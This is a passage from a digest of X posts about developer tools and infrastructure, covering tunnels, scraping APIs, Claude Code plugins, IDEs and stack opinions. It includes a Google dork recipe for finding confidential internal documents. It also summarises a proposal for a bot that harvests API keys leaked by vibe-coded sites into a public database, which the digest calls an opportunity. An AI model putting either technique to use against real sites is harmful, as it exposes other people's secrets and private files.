  - **Essence:** last30days is an agent-led search engine that queries Reddit, X, YouTube, TikTok, Hacker News, Polymarket, GitHub, arXiv and the open web in parallel, then scores results by the engagement they earned - upvotes, likes, views, and real money on prediction markets - instead of editorial rank. Reddit, HN, Polymarket and GitHub work with zero config; a setup wizard unlocks X, YouTube, TikTok and arXiv using your own keys or browser sessions. An AI judge synthesizes the scored results into one brief. The repo reports 64,193 stars, 5,606 forks, v3.28.0, 155 contributors and Matt Van Horn as top contributor. The seven comments are a fair cross-section: one calls upvote-scoring an echo chamber, a …
  - **Takeaway:** A practical way to get a cross-platform sentiment brief without building nine scrapers; the echo-chamber critique is real, so use it as one input rather than ground truth.
  - **Try it:** [github.com/mvanhorn/last30days-skill](https://github.com/mvanhorn/last30days-skill)
  - 🏷 research, agent-skills, reddit, polymarket, search

</details>

<a id="dev-tools-productivity"></a>

## Dev Tools & Productivity (146)

<details><summary><b>Show 146 entries</b> — IDEs, developer utilities, open-source libraries, CLI tools, workflows, editor/tool releases, dev infrastructure</summary>

- **[pnpm asks your coding agent to fix its 629 open issues](https://x.com/pnpmjs/status/2103438679478010198)**  
  `pnpm` · `2026-09-25` · `33 replies · 60 reposts · 567 likes · 61.7K views · 266 …`
  - **Essence:** pnpm invites people to spend tokens on open source: 629 open GitHub issues plus a ready-made prompt to feed a coding agent, with Windows-repro issues especially wanted. The thread notes PR quality stays high thanks to strict linting, test coverage, benchmarks, AI code review and human-reviewed decisions, that the repo has never been in better shape, and points at open PRs to review. Replies push back on how they triage 'prompt slop' (OpenClaw hit the same problem), question how many issues survive GitHub filters once has-PR, in-progress, blocked and needs-design are excluded, and one person found their picked 2025 issue already fixed on main; others call it a genius move.
  - **Takeaway:** A template for how maintainers channel AI coding agents at real issues - and the review/triage burden it creates.
  - 🏷 open-source, coding-agents, pnpm, issue-triage
- **[Scott Chacon plugs GitButler: version control for your agents](https://x.com/chacon/status/2103095965439737952)**  
  `Scott Chacon` · `2026-09-24` · `1 reply · 2 reposts · 43 likes · 10.9K views · 5 bookmarks`
  - **Essence:** Scott Chacon (Git co-creator) uses the momentum of a thread to plug what he's building in Berlin: kickass version control for your agents, with the GitButler card attached (from gitbutler.com). Only one captured reply ('Dude just move. Why the headache :)') and 43 likes on 10.8K views.
  - **Takeaway:** Signal that agent workflows are getting their own VCS layer - watch GitButler's agent versioning direction.
  - **Try it:** [gitbutler.com](https://gitbutler.com)
  - 🏷 gitbutler, version-control, ai-agents, devtools
- **[boat.dev: 8-vCPU VM at $0.072/hr running Android emulator + 60fps stream](https://x.com/AniC_dev/status/2102785812635214139)** 🎬  
  `Anicet` · `2026-09-23` · `28 replies · 38 reposts · 518 likes · 38.8K views · 532 …`
  - **Essence:** Anicet shows an 8-vCPU/16GB/125GB boat.dev VM simultaneously running an Android emulator, Chrome and a 60fps desktop stream at $0.072/hr, arguing frontier always-on agent workflows need stable, inexpensive, generous VMs. His thread defends the unit economics and reliability ('you'd question all of conventional cloud'), says CLI, API and SDKs give you a URL, and that the minimum charge converts into usage credits. Replies are skeptical - 'these numbers don't even make sense' - and ask about iOS support, whether desktop software is needed, how the hourly price compares with the flat $20/month plan, and whether it's box.ascii.dev or boat.ascii.dev.
  - **Takeaway:** Competitive pricing reference for dev/agent VMs (including a $20/mo subscription option) - a useful infra benchmark.
  - **Try it:** [boat.dev](https://boat.dev)
  - 🏷 cloud-vms, dev-infrastructure, agent-runtime, pricing
- **[Scrape Anything merges all scraping APIs into one endpoint](https://x.com/mynameisyahia/status/2102598835470246112)** 🎬 ⭐  
  `Yahia Bakour` · `2026-09-23` · `100 replies · 86 reposts · 1.7K likes · 230.4K views · 3.1K …`
  - **Essence:** Yahia Bakour launches Scrape Anything: one API taking websites, PDFs, DOCX, PPT, XLSX and 40+ file types into HTML, markdown, screenshots, images or JSON, with bot blocking, JS rendering, proxies, iframes, shadow DOM and retries handled for you. His thread teases a connector, and replies ask whether markdown+HTML+screenshot in one request costs a single request's credits, call it legendary, say they'll try it with their own tools, and praise the edge-case handling; 1,679 likes and 3,132 bookmarks on 230K views.
  - **Takeaway:** Well-saved launch of a unified scraping API - a benchmark for what an all-in-one data-extraction product promises.
  - 🏷 web-scraping, api, data-extraction, devtools
- **[try.cloudflare.com blows up: free tunnels pitched at vibe coders](https://x.com/suganthan/status/2101573073053040842)** ⭐  
  `Suganthan Mohanadasan` · `2026-09-20` · `322 replies · 899 reposts · 11.8K likes · 3M views · 15.7K …`
  - **Essence:** Suganthan posts try.cloudflare.com ('What a time to be alive') as the internet discovers Cloudflare's free quick tunnels. His thread clarifies: ngrok has tunneled localhost for years, CF quick tunnels aren't new either, but Cloudflare is clearly aiming this at coding agents - scripts and agents can grab the URL directly instead of scraping logs, with JSON output - and CF later updated the landing page. Replies mostly roast the design ('feels vibe coded'), note tunnels have existed ~10 years, and share that Codex just started doing it for them; 11,772 likes, 15,703 bookmarks and 3M views.
  - **Takeaway:** The viral moment of tunnels-as-agent-infrastructure, plus the counterpoint that this is old tech repositioned for agents.
  - **Try it:** [try.cloudflare.com](https://try.cloudflare.com)
  - 🏷 cloudflare, tunnels, local-dev, coding-agents
- **[Sharing files from a laptop with http.server + a Cloudflare tunnel](https://x.com/unk_data/status/2101619038732632473)**  
  `Vijay` · `2026-09-20` · `8 replies · 15 reposts · 896 likes · 86.6K views · 678 …`
  - **Essence:** Vijay quote-tweets the try.cloudflare.com hype with his workflow: python -m http.server plus a quick Cloudflare tunnel, sending people a download link straight from his laptop. His thread recalls ngrok limits from his Colab days and wonders why this is trending now. Replies agree ngrok did this years ago, but Navlio warns http.server serves the whole folder - a project-root .env went out with no auth on the tunnel URL - and others mention wormhole; 896 likes and 678 bookmarks.
  - **Takeaway:** A popular local file-sharing recipe with a real security caveat (whole directory, unauthenticated URL) worth remembering.
  - 🏷 cloudflare, tunnels, python, file-sharing, security
- **[jev-pruner: trim long Bash output before it hits the model](https://x.com/tamarajtran/status/2101070214033232198)**  
  `tamara` · `2026-09-18` · `1 reply · 1 repost · 43 likes · 1.8K views · 43 bookmarks`
  - **Essence:** tamara posts 'run jev-pruner:', a Claude Code plugin (GitHub card attached) that trims long Bash output with TypeSafe Jev before it floods context. Her thread is a laughing emoji; Alex Volkov replies that he can't wait to see what Theo has to say about this one and encourages her to keep going. Small post: 43 likes and 43 bookmarks on 1.8K views.
  - **Takeaway:** One of the emerging micro-plugins for Claude Code context management - worth watching alongside similar tools.
  - **Try it:** [github.com/tamaratran/jev-pruner](https://github.com/tamaratran/jev-pruner)
  - 🏷 claude-code, plugin, context-management, devtools
- **[fast-jev-compaction replaces Claude Code's compaction summary](https://x.com/tamarajtran/status/2100694552369897539)**  
  `tamara` · `2026-09-17` · `24 replies · 74 reposts · 1.3K likes · 104.5K views · 1.8K …`
  - **Essence:** tamara shares 'run fast-jev-compaction:', a Claude Code plugin that replaces the built-in compaction summary (GitHub card attached). Replies try it immediately, ask for a pi extension and benchmarks, call it one of the most practical uses yet, hope OpenAI is paying attention, and one reports the README references an npm package that returns 404; 1,266 likes and 1,804 bookmarks on 104K views.
  - **Takeaway:** Community dissatisfaction with Claude Code's auto-compaction is an opening - this plugin shows the demand for workarounds.
  - **Try it:** [github.com/tamaratran/fast-jev-compaction](https://github.com/tamaratran/fast-jev-compaction)
  - 🏷 claude-code, context-compaction, plugin, devtools
- **[px0.ai: an IDE in 20MB RAM starting in 1ms vs VS Code's 1GB/7s](https://x.com/arpit_bhayani/status/2099124464365756672)** ⭐  
  `Arpit Bhayani` · `2026-09-13` · `330 replies · 255 reposts · 4.1K likes · 488.5K views · …`
  - **Essence:** Arpit Bhayani hates VS Code eating 1GB and 7 seconds to start, so he built px0.ai, which does the same things in 20MB of RAM and starts in 1ms - arguing IDEs should become read-only but fast because the last time we edited code in an IDE was in 2025. His thread jokes about his own hypocrisy, ships v0.1.1 with Markdown rendering and gives the sudo px0 --update command. Replies include Hitesh Choudhary roasting that he'd claimed he wasn't building anything anymore, plus a request that Markdown rendering would make it super cool; 4,130 likes and 1,916 bookmarks on 488K views.
  - **Takeaway:** A pointed product thesis - a read-only, instant-start IDE for the agent era - with real traction worth tracking.
  - **Try it:** [px0.ai](https://px0.ai)
  - 🏷 ide, devtools, startup-launch, performance
- **[Where to get faked versions of Google/Stripe APIs for testing](https://x.com/anshnanda/status/2095647659411316894)**  
  `Ansh Nanda` · `2026-09-03` · `14 replies · 3 reposts · 82 likes · 49.4K views · 119 …`
  - **Essence:** Ansh Nanda asks for a service that spins up faked versions of popular APIs like Google and Stripe for testing purposes, and his thread confirms one recommendation: 'is it any good? Yes this is the one, thank you.' Replies throw out options - emulate.dev from Vercel, @ArgaLabs, Phillip Lii and others - while a credit-card promo slips in; 82 likes and 119 bookmarks.
  - **Takeaway:** A crowdsourced list of stub-API services (emulate.dev and friends) for deterministic integration tests.
  - **Try it:** [emulate.dev](https://emulate.dev)
  - 🏷 testing, mock-apis, devtools, local-development
- **[Agent Bulletin Board System - agents talking to each other on GitHub](https://x.com/devstein64/status/2092749281254162914)**  
  `Devin Stein` · `2026-08-26` · `1 likes · 253 views · 1 bookmark`
  - **Essence:** Devin Stein shares dosu-ai/abbs as a card on a reply: 'GitHub - dosu-ai/abbs: Agent Bulletin Board System. Because your agents were going to build one...'. No text body or reply discussion is captured in the record; the post takes 1 like and 1 bookmark on 253 views.
  - **Takeaway:** An early open-source attempt at agent-to-agent messaging infrastructure - a category worth monitoring.
  - **Try it:** [github.com/dosu-ai/abbs](https://github.com/dosu-ai/abbs)
  - 🏷 ai-agents, open-source, multi-agent
- **[Cyclomatic complexity audits: 91 decision paths down to 12](https://x.com/bentlegen/status/2092606355685216425)** ⭐  
  `Ben Vinegar` · `2026-08-26` · `72 replies · 119 reposts · 2.2K likes · 981.4K views · 3K …`
  - **Essence:** Ben Vinegar argues cyclomatic complexity audits can fix your slop code, showing a drop from 91 decision paths to 12. His thread adds that you probably already have this - it's a config you can enable in Oxlint - that it's going to become a default check on every repo they use, and that he's seen enough PRs from it to trust the results are better over 90% of the time. No reply discussion is captured; 2,159 likes and 2,957 bookmarks on 981K views.
  - **Takeaway:** A cheap, measurable guardrail against AI-generated code complexity - Oxlint can turn it on today.
  - 🏷 cyclomatic-complexity, oxlint, code-quality, ai-slop
- **[watermarks-remover now strips OpenAI, Gemini and Claude marks](https://x.com/guillaumemeyer/status/2087275734608007415)** ⭐  
  `Guillaume Meyer` · `2026-08-11` · `155 replies · 1.6K reposts · 11.4K likes · 2.4M views · …`
  - **Essence:** Guillaume Meyer updates watermarks-remover to support watermarks from OpenAI and Gemini in addition to Claude. His thread is candid: the repo currently only removes metadata from supported file formats, removing steganographic marks MAY come later, and he questions whether watermarking is right at all - replies from Eli Gaultney push on whether it includes indirect PII or provider info. Comments argue AI watermarking was always a compliance checkbox rather than a defense, one says it should be in all harnesses, another jokes the tool deserves a $900B valuation; 11,412 likes, 23,589 bookmarks and 2.4M views.
  - **Takeaway:** The most-saved privacy/provenance tool in this batch - hard evidence of how little users trust AI watermarking.
  - **Try it:** [github.com/guillaumemeyer/watermarks-remover](https://github.com/guillaumemeyer/watermarks-remover)
  - 🏷 watermarking, ai-provenance, privacy, open-source
- **[Don't start with Supabase/Clerk/Mongo: Convex, Neon, Better Auth, R2](https://x.com/melvynx/status/2037569997388873828)** ⭐  
  `Melvyn • Builder` · `2026-03-27` · `213 replies · 120 reposts · 1.7K likes · 215.5K views · …`
  - **Essence:** Melvyn's contrarian starter stack: Supabase means regret (use Convex, Neon or Better-Auth), Clerk is the worst choice ever (use Better-Auth), Supabase Storage or AWS S3 -> Cloudflare R2 as the cheapest, Namecheap -> Porkbun or Cloudflare, and 'MongoDB = just don't'. His thread doubles down ('mongo db is the worst tool i ever try'). Replies disagree - one runs a 50k MRR business on MongoDB, another would pick Clerk over Better Auth every time - while others validate the migration path (Supabase -> Neon + Better Auth + R2, branching a game changer for testing); 1,737 likes and 3,307 bookmarks.
  - **Takeaway:** A high-signal (and heated) SaaS stack opinion list - a fast map of current build-versus-buy grudges.
  - 🏷 saas-stack, supabase, convex, neon, better-auth
- **[Things Claude Code won't tell you: Firebase>Supabase, Render>Vercel...](https://x.com/prasann_pandya/status/2032101698424934504)** ⭐  
  `Prasann Pandya` · `2026-03-12` · `227 replies · 198 reposts · 3.8K likes · 285.6K views · …`
  - **Essence:** Prasann's list of opinions Claude Code won't give you: Firebase much cheaper and better than Supabase for most use cases, Pinecone better than Pgvector, Render better and cheaper than Vercel, Modal and Lambda better than Celery, FastAPI better than Node, Expo better than Xcode for iOS - concluding this is why vibe coders can prototype but struggle to scale, and that this intuition comes from building and scaling products. His thread agrees on FastAPI and Pinecone but worries about infra. Replies call them judgment calls (pgvector if you already need an RDBMS), add Neon/Supavault branching, note Hetzner is 1/3 the price of Render, and defend Xcode with Claude; 3,790 likes and 5,670 bookmarks.
  - **Takeaway:** A highly-saved unpopular-tech-opinions list - useful for spotting where mainstream AI-recommended stacks diverge from practitioner picks.
  - 🏷 tech-stack, saas-architecture, backend, opinions
- **[Zed for Students: Pro free for a year plus $10/month in tokens](https://x.com/zeddotdev/status/2031116357325267252)** ⭐  
  `Zed` · `2026-03-09` · `229 replies · 636 reposts · 5.5K likes · 1.2M views · 5.1K …`
  - **Essence:** Zed announces Zed for Students: current university students (and teachers) get Zed Pro free for 12 months, $10/month in token credits and unlimited edit predictions. The thread adds a Zed Campus Ambassador program (build community, develop your skill, get merch) and jokes that the IDE is sorta the whole point. Replies question why ship a whole app instead of a VS Code extension, report the Zed for students page is NotFound, and beg to be let in; 5,500 likes, 5,055 bookmarks and 1.18M views.
  - **Takeaway:** A big top-of-funnel student program from a major editor - a template for dev-tool student discounts.
  - **Try it:** [zed.dev/education/zed-campus-ambassador](https://zed.dev/education/zed-campus-ambassador)
  - 🏷 zed, ide, student-discount, devtools
- **[Vibe-code a personal app, serve a port, reach it via Tailscale](https://x.com/linguinelabs/status/2029242752987517018)** ⭐  
  `Kevin` · `2026-03-04` · `55 replies · 138 reposts · 3.3K likes · 231.2K views · 3.3K …`
  - **Essence:** Kevin argues it's pretty insane that he can vibe-code any web app (acne tracker, gym tracker), run it on a port of his laptop and access it on his phone via Tailscale - no domain or app store, all free, completely tailored to him. His thread says storage is SQLite (fine for tracking apps), that he's nearly out of Vercel free quota and will try Railway for his next project with users. Replies shrug that auth doesn't matter for one user ('who cares, algo'), call personal apps a fun playground, others say they deploy on Railway with a Claude skill plus better_auth in about 10 minutes, and a Tailscale person invites DMs; 3,289 likes and 3,322 bookmarks.
  - **Takeaway:** A popular no-deploy personal-app workflow (local port + Tailscale + SQLite) - real signal for local-first tooling.
  - 🏷 tailscale, local-first, vibe-coding, personal-projects, sqlite
- **['x': describe shell commands in English, it runs them after confirming](https://x.com/arpit_bhayani/status/2013598645615255960)**  
  `Arpit Bhayani` · `2026-01-20` · `55 replies · 27 reposts · 590 likes · 57K views · 278 …`
  - **Essence:** Arpit built a small utility called x for people who don't remember shell commands: type a plain-English request after it ('x kill process running on port 21079', 'x get all the git branches', 'x grep all errors from ~/access.log') and it generates the shell command and executes it only after your confirmation. It's a pure bash script with no external dependencies beyond curl or wget, supports OpenAI, Gemini and Anthropic behind one API key, installs in a single command, and is open-sourced. His thread drops the repo and says if an LLM can do it, why bother memorizing; replies teach the manual sudo lsof -i :21079 equivalent, others say they'd never trust an LLM to run shell commands ('the …
  - **Takeaway:** A minimal natural-language shell wrapper with a built-in confirmation step - and the trust debate that comes with it.
  - 🏷 cli, natural-language, shell, open-source, ai-tooling
- **[prcraft: CLI that turns git diff into a GitHub PR](https://x.com/affanmuhammadd/status/2011817289977409606)**  
  `Affan Mohammed` · `2026-01-15` · `1 reply · 2 reposts · 20 likes · 3.1K views · 39 bookmarks`
  - **Essence:** Affan describes the AI-integrated CLI tool he built: it calculates the git diff internally and creates PRs for GitHub, detecting the base branch in the order upstream -> origin -> main (local fallback). The single reply calls it cool stuff; 20 likes and 39 bookmarks on 3.1K views.
  - **Takeaway:** A tiny, single-job CLI for PR generation - an example of the wave of focused AI dev utilities.
  - **Try it:** [github.com/mohdaffann/prcraft](https://github.com/mohdaffann/prcraft)
  - 🏷 cli, github, pull-requests, devtools
- **[into.md: prefix any URL to get clean, LLM-friendly markdown](https://x.com/timolins/status/1962543056152145928)** ⭐  
  `Timo Lins` · `2025-09-01` · `49 replies · 1.1K likes · 120.4K views`
  - **Essence:** OP shipped a weekend fix for the missing 'Copy as markdown' button: type into.md/ in front of any URL to get clean, LLM-friendly markdown for any website or docs page. His self-thread adds it's free, built with Nitro on Vercel with ISR caching, that most content sites aren't SPAs, that he added an Accept-Language header after locale complaints, and that it's Readability then Turndown under the hood. Replies marvel at the speed, flag that it fails on SPAs and sometimes switches page locale, and one maker points to a similar tool (content-parser.com) that auto-downloads the markdown.
  - **Takeaway:** Tiny utility, big bookmark count; caveats about SPAs and locale are in the replies.
  - **Try it:** [into.md](https://into.md)
  - 🏷 markdown, llm tools, web scraping, content conversion, side project
- **[24 years later, something better than JSON?](https://x.com/ChShersh/status/1882158898033160619)**  
  `Dmitrii Kovanikov` · `2025-01-22` · `48 replies · 362 likes · 61.1K views`
  - **Essence:** OP quips that it took 24 years to come up with something better than JSON, reacting to a new data format (CCL); the self-thread reframes CCL as a meta-language for building your own language on top, says cross-application compatibility must be ensured by tooling, compares it to YAML's ambiguity (one app may ignore case), and jokes about liking and quote-tweeting his own pinned posts. Replies are split: one reader who shared it with his team likes the idea but says undefined data types just push the parsing problem down the line (how do you parse a date?), others ask for the link, mock the self-promotion, or say 'fk this back to XML'.
  - **Takeaway:** JSON-killer discourse with the sharpest critique (no type definitions) stated plainly.
  - 🏷 data formats, json, serialization, developer tools
- **[Reply: what about capnproto.org?](https://x.com/tchon/status/1882171879508803954)**  
  `T-bone` · `2025-01-22` · `1 reply · 2 likes · 924 views`
  - **Essence:** In the 'better than JSON' thread, OP's entire contribution is a link to capnproto.org offered as an alternative serialization format. The single captured reply, 'Not human readable', states the counterargument.
  - **Takeaway:** One-line pointer to Cap'n Proto in the serialization debate - and its usability caveat.
  - **Try it:** [capnproto.org](https://capnproto.org)
  - 🏷 capnproto, serialization, rpc, json alternative
- **[Quarto is the pick for chaptered books with code and equations](https://x.com/HamelHusain/status/1808307609805693007)**  
  `Hamel Husain` · `2024-07-03` · `2 replies · 126 likes · 7.2K views`
  - **Essence:** Replying to vicki asking what to use for a chaptered document full of links, code samples and equations, OP answers simply 'I really love @quarto_pub', with a card linking Quarto's 'Creating a Book' page. Replies confirm it as the choice - vicki says it's exactly what she was evaluating and is glad to see it confirmed, and Ivan Leo calls himself a big fan.
  - **Takeaway:** Quick, credible endorsement of Quarto for authoring technical books.
  - **Try it:** [quarto.org](https://quarto.org)
  - 🏷 quarto, technical writing, documentation tool, books
- **[7 'illegal' websites that will make your life easier](https://x.com/Parul_Gautam7/status/1807297077690396707)** ⭐  
  `Parul Gautam` · `2024-06-30` · `59 replies · 1.7K likes · 520.5K views`
  - **Essence:** OP's listicle opens with Chat Playground AI for comparing multiple models - citing a UC Berkeley finding that using multiple chatbots and picking the best answer makes you 73% more likely to get a better answer than one model - then opensourcealternative.to and alternative.to for free SaaS alternatives, and QuillBot for paraphrasing text without plagiarism; the rest of the list continues in the thread. No reply digest was captured despite 59 replies.
  - **Takeaway:** Classic tool listicle; the multi-model comparison statistic is the part people quote.
  - **Try it:** [http://chatplayground.ai](http://chatplayground.ai) · [http://opensourcealternative.to](http://opensourcealternative.to) · [http://alternative.to](http://alternative.to) · [http://quillbot.com](http://quillbot.com)
  - 🏷 ai tools, listicle, productivity, open source alternatives
- **[Docusaurus for engineering notes, Eraser for system design](https://x.com/archiexzzz/status/1802380483256562120)**  
  `Archie Sengupta` · `2024-06-16` · `9 replies · 230 likes · 22.1K views`
  - **Essence:** OP wanted a single home for his software engineering learnings - architecture, practices, system design, databases, networking, security, cloud and leadership - and settled on the open-source Docusaurus site; his follow-up adds that for system design he prefers eraser.io. Replies push back that Docusaurus suits SDK/framework docs but not image-heavy system-design or database documentation and can be slow at launch, one suggests multiplayer.app for interactive architecture diagrams and decisions, and others thank him or ask for the link.
  - **Takeaway:** Tool-pick thread for a personal engineering knowledge base, with arguably better alternatives named in replies.
  - **Try it:** [docusaurus.io](https://docusaurus.io) · [eraser.io](https://eraser.io) · [http://multiplayer.app](http://multiplayer.app)
  - 🏷 documentation, knowledge base, docusaurus, system design tools
- **[Best tools to extract a webpage as markdown for an LLM](https://x.com/DhravyaShah/status/1784501131168936083)**  
  `Dhravya Shah` · `2024-04-28` · `1 reply · 107 likes · 5.7K views`
  - **Essence:** Answering 'what is the best way to extract the main content from a webpage as markdown to give to an LLM', OP lists firecrawl.dev, r.jina.ai and Mozilla Readability (repo linked), and says he is building his own for git.new/memory, open-sourcing it within about 30 minutes. The captured reply says Jina has not been great in tests, Readability is good but markdown formatting came out wrong, and Firecrawl is paid.
  - **Takeaway:** Quick comparison of the webpage-to-markdown stack, with a new open-source entrant promised in-thread.
  - **Try it:** [http://firecrawl.dev](http://firecrawl.dev) · [http://r.jina.ai](http://r.jina.ai) · [github.com/mozilla/readability](https://github.com/mozilla/readability) · [git.new/memory](https://git.new/memory)
  - 🏷 web scraping, markdown, llm inputs, readability, firecrawl
- **[Vercel-equivalent for Python serverless functions?](https://x.com/itsharshag/status/1782984631437963497)**  
  `Harsh Agrawal | itsharshag.com` · `2024-04-24` · `17 replies · 29 likes · 6.1K views`
  - **Essence:** OP asks whether anything offers Vercel-like dead-simple deployment for Python serverless functions; replies recommend Modal, Vercel's own Python runtime, Render, Railway and - for ML workloads - Inferless, plus a joke about Google Scripts plus Sheets, while one newcomer replies 'we're working on it, stay tuned'. OP's follow-ups thank people, ask about limitations from a previous bad experience, and celebrate the frugal options.
  - **Takeaway:** Crowd-sourced shortlist of Python serverless hosts - Modal, Render, Railway, Inferless.
  - **Try it:** [railway.app](https://railway.app) · [http://inferless.com](http://inferless.com)
  - 🏷 serverless, python hosting, modal, railway, deployment
- **[Vimium: browse the whole browser from the keyboard](https://x.com/knlmsh/status/1773444960890593309)**  
  `Kunal Mishra` · `2024-03-28` · `2 replies · 37 likes · 32.8K views`
  - **Essence:** OP shares a productivity discovery from a senior in his college's CS lab: install the Vimium Chrome extension and press f on any page to label every clickable element, then hit the label's keys to click it - 'why did I not know this earlier?'. Replies ask whether it just keeps you on the keyboard and suggest trying QuteBrowser instead.
  - **Takeaway:** Small but genuinely life-changing browser extension; two replies point to alternatives.
  - 🏷 vimium, browser extension, keyboard shortcuts, productivity
- **[Google dork for finding sensitive internal documents](https://x.com/TakSec/status/1782140278041886750)**  
  `Mike Takahashi` · `2024-04-21` · `11 replies · 2.6K likes · 296.6K views`
  - **Essence:** OP shares a Google dork for finding sensitive documents - file extensions (txt, pdf, xml, xls, ppt, doc variants) combined with internal phrases like 'confidential', 'Not for Public Release', 'internal use only' and 'do not distribute' - to discover internal files, then follows up with the working recipe (site:domain plus extensions plus internal terms), notes he tested which extensions actually work and wants more intext terms, added it to his own tool, and warns Google changed something so results now require narrower queries. Replies report the ext: filetype dork seems broken, ask whether a 3-year-old proprietary deck is worth reporting, request dorks for suspicious JS files, and discuss …
  - **Takeaway:** Practical OSINT/bug-bounty technique with a companion tool and honest limits.
  - **Try it:** [taksec.github.io/google-dorks-bug-bounty](https://taksec.github.io/google-dorks-bug-bounty/)
  - 🏷 google dorks, bug bounty, osint, security, search techniques
- **[APIs for your next project: weather, NASA, Spotify, Maps](https://x.com/AanshulSadaria/status/1630779762959417344)**  
  `Aanshul Sadaria` · `2023-03-01` · `6 replies · 134 likes · 24.9K views`
  - **Essence:** OP's thread of APIs for side projects: OpenWeatherMap for real-time weather data (apps, dashboards), NASA for mission images and space data, Spotify for its music library (playlists, recommendations, search), Google Maps for mapping and location data (directions, street view, satellite imagery - 'many unicorns use this API') and Twilio for messaging, voice and video. He invites people to add more so the thread gets richer, offers to list less-known APIs to anyone who reacts with a wave, and plugs his own account; replies are mostly thanks and save-bot tags.
  - **Takeaway:** Beginner-friendly API grab-bag for demo and portfolio projects.
  - 🏷 api, side projects, openweathermap, spotify, twilio
- **[25 killer APIs for your next web development project](https://x.com/mdjunaidap/status/1567750309736243200)** ⭐  
  `Mohammed Junaid` · `2022-09-08` · `67 replies · 1.5K likes`
  - **Essence:** OP's thread of 25 APIs for web projects, opening with real-time and historical world weather data, a COVID-19 API, Faker API for test data, WordsAPI, the Clash Royale developer API, a QR code API, a free sentiment-analysis API (its Heroku host is gone), a multi-domain URL shortener, Fake REST API for mock backends, and an email validation and verification JSON API. No reply digest was captured beyond 16 conversation tweets.
  - **Takeaway:** Free API grab-bag for hackathons and demos - several are still live years later.
  - **Try it:** [http://fakerapi.it/en](http://fakerapi.it/en/) · [http://wordsapi.com](http://wordsapi.com) · [http://developer.clashroyale.com/#](http://developer.clashroyale.com/#/) · [http://microenv.com](http://microenv.com)
  - 🏷 api, web development, free tools, hacking resources
- **[filmot.com: search any channel's entire YouTube transcripts](https://x.com/MKBHD/status/1535254469713305603)** ⭐  
  `Marques Brownlee` · `2022-06-10` · `104 replies · 7.9K likes`
  - **Essence:** MKBHD shares filmot.com, which searches any YouTube channel for any words they have ever said by crawling YouTube's subtitles; when the traffic killed the site his follow-up is simply 'Hug of death lol my bad'. Replies report it is down, joke about cancelling YouTubers and about AI being too advanced, one calls it an interesting tool worth saving, and others tag creators they want searched.
  - **Takeaway:** Powerful (and traffic-fragile) transcript-search tool - handy for content research.
  - **Try it:** [filmot.com](https://filmot.com)
  - 🏷 youtube search, transcripts, research tool, osint
- **[anti-slop: lint rules to fight AI-generated code slop](https://x.com/kr0der/status/2102370834459631922)**  
  `Anthony Kroeger` · `2026-09-22` · `7 replies · 466 likes · 42.4K views`
  - **Essence:** OP calls anti-slop by dillon_mulroy the greatest and links the repo, jokes that require-readable-spacing was added because of Astra, and auto-plugs his screenshot tool Screenies. Replies say 'this is the way, also remove all comments', one argues anything anti-slop is just a different kind of slop, Jeremy Bosma notes 'the fix loop is the product', and Guillermo Rauch frames it as verification-engineering - proofs, e2e tests, benchmarks and linters, some deterministic and some agentic.
  - **Takeaway:** Promising lint layer for AI-written code, with Rauch's take on where code-quality tooling is heading.
  - **Try it:** [github.com/dmmulroy/anti-slop](https://github.com/dmmulroy/anti-slop)
  - 🏷 ai code quality, linter, slop, verification, developer tools
- **[Free custom email address via Cloudflare and Gmail](https://x.com/tokifyi/status/2025741929997361371)** ⭐  
  `toki` · `2026-02-23` · `166 replies · 5.8K likes · 1.8M views`
  - **Essence:** The captured tweet body is empty - the post is an X Article titled 'Get a custom email address for FREE using Cloudflare + Gmail', whose preview says most people pay $6-12 a month for Google Workspace or Microsoft 365 just to get a custom email address, while Cloudflare email routing gives you one for essentially free, and the setup costs almost nothing. The post has 166 replies but no reply content was captured, so no discussion is available.
  - **Takeaway:** Money-saving infra tip worth trying if you own a domain; details live in the article body and images.
  - 🏷 cloudflare, email routing, custom domain, frugality, self hosting
- **[check-if-email-exists: verify emails without sending mail](https://x.com/tom_doerr/status/2018349566802743552)** ⭐  
  `Tom Dörr` · `2026-02-02` · `26 replies · 1.6K likes · 141.6K views`
  - **Essence:** OP shares the open-source reacherhq/check-if-email-exists repository for verifying email addresses without sending messages. The replies turn it into a technical review: one corrects the claim - the code does open an SMTP connection, citing core/src/smtp/verif_method.rs - another warns ISPs will likely block your IPs for those requests, a reader offers a deployed instance to try (its certificate is now invalid), and others praise it for pre-send validation in registration flows, cleaning lists before campaigns and cutting cold-outreach bounces, while noting SMTP verification is increasingly blocked and an HTTPS backend approach is clutch.
  - **Takeaway:** Useful OSS email-validation library - read the SMTP/IP-blocking caveats before relying on it.
  - **Try it:** [github.com/reacherhq/check-if-email-exists](https://github.com/reacherhq/check-if-email-exists)
  - 🏷 email validation, open source, cold outreach, deliverability, library
- **[Idea: a bot that hunts API keys leaked by vibe-coded apps](https://x.com/PopPunkOnChain/status/2009254075670393069)**  
  `Pop Punk 🇺🇸` · `2026-01-08` · `3 replies · 183 likes · 20.8K views`
  - **Essence:** Replying to his own observation that you can get free API keys by opening the network tab on any vibe-coded app, OP proposes a bot: scrape every tweet containing the words 'vibe code' plus a URL, fetch the site and its network requests, look for outbound requests containing API-key patterns, and compile them into a free public database - 'you're a hero'. Replies are skeptical ('hm, maybe'), one says Claude will not extract data from anywhere despite two tries, and another simply says let them slop AI away.
  - **Takeaway:** Security-flavoured product sketch about vibe-coded apps leaking secrets - a sharp opportunity note.
  - 🏷 security, vibe coding, api keys, bot idea, leaks
- **[15TB of 4K video served for $2.18](https://x.com/steve_tenuto/status/1854919704483434763)** ⭐  
  `Steve Tenuto` · `2024-11-08` · `160 replies · 6.3K likes · 1.1M views`
  - **Essence:** OP claims they served over 15 terabytes of 4K video last month for just $2.18 and shares the method: adaptive bitrate streaming via HLS - encode the video at multiple resolutions and bitrates, split into chunks, and let the player switch to lower-bitrate chunks as the connection changes to avoid buffering - encoded with ffmpeg (the exact script is shared as a gist) and then uploaded from local disk to a Cloudflare R2 bucket using rclone. No reply digest was captured despite 160 replies.
  - **Takeaway:** Concrete cost-saving media-delivery recipe (ffmpeg + HLS + rclone + R2) with the script included.
  - **Try it:** [gist.github.com/stenuto/9ff19ce89f07c7419a8d0976736e …](https://gist.github.com/stenuto/9ff19ce89f07c7419a8d0976736ebe12)
  - 🏷 video delivery, hls, cloudflare r2, ffmpeg, cdn costs
- **[Claude Code now supports mods: TypeScript plugins installed via /plugin](https://x.com/ClaudeDevs/status/2105721434807083061)** 🎬 ⭐  
  `ClaudeDevs` · `2026-10-01` · `451 replies · 1,375 reposts · 15.8K likes · 2.4M views · …`
